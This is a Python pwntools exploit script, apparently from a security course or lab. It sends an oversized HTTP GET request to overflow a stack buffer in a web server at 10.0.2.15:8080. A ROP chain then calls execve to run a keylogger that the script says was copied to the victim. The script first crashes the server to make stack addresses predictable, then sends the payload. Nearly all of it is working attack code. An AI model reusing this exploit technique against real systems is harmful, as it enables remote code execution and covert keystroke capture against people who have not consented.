#!/usr/bin/env python3

from pwn import *
from time import sleep

server_addr = "10.0.2.15"
port = 8080

original_rbp = 0x7ffff760aa70
input_buffer_rbp_offset = 0x250 # The vulnerable buffer begins at rbp - 0x250
input_buffer_prefix_len = 49

message_prefix = b"GET /data.txt HTTP/1.1\r\n"

# Exactly 8 bytes. Copy the keylogger to the victim as ./keylog.
keylogger = b"./keylog"

from struct import pack

# Padding goes here
# ROP Chain writes the path into .data
p = b''

p += pack('<Q', 0x0000000000403538) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403539) # pop rax ; ret

p += b'./keylog'

p += pack('<Q', 0x0000000000403534) # mov qword ptr [rdx], rax ; ret
p += pack('<Q', 0x0000000000403538) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403547) # xor rax, rax ; ret
p += pack('<Q', 0x0000000000403534) # mov qword ptr [rdx], rax ; ret

# "./keylog\0"

p += pack('<Q', 0x0000000000402820) # pop rdi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406220) # @ .data
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000402599) # pop rsi ; pop rbp ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding
p += pack('<Q', 0x0000000000403538) # pop rdx ; pop rax ; ret
p += pack('<Q', 0x0000000000406228) # @ .data + 8
p += pack('<Q', 0x4141414141414141) # padding

# rdi = "./keylog"    rsi = [NULL]    rdx = [NULL]

p += pack('<Q', 0x0000000000403547) # xor rax, rax ; ret

# sets rax to 59 by incrementing it 59 times but the server accepts requests of at most 1023 bytes 

# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
# p += pack('<Q', 0x000000000040354b) # inc rax ; ret
p += pack('<Q', 0x0000000000403539) # pop rax ; ret
p += pack('<Q', 0x000000000000003b) # 59
p += pack('<Q', 0x000000000040356b) # syscall
    



# Build the payload
padding_size = input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(message_prefix)
sc2_exploit = message_prefix
sc2_exploit += b"q" * padding_size
sc2_exploit += p
sc2_exploit += b"\r\n\r\n"

if b"\x00" in sc2_exploit:
    print("Payload contains NUL bytes")
    print("First NUL offset:", sc2_exploit.find(b"\x00"))

crash_payload = (message_prefix + b"q" * ( input_buffer_rbp_offset + 8 - input_buffer_prefix_len - len(message_prefix))+ b"B" * 8+ b"\r\n\r\n")

### PERFORM THE ATTACK ###
r = remote(server_addr, port)
print(f"Sending crash")
r.send(crash_payload) # Send crash payload
#The crash is intended to reset the server's state so the next connection gets a predictable stack address.
# You can read the response using `r.recv()` or `r.recvall()`
r.close()

sleep(2)# Let the server restart

r = remote(server_addr, port)
print(f"Sending ROP payload of {len(sc2_exploit)} bytes")
r.send(sc2_exploit)# Send attack payload
try:
    print(r.recvall(timeout=5))
except EOFError:
    pass
r.close()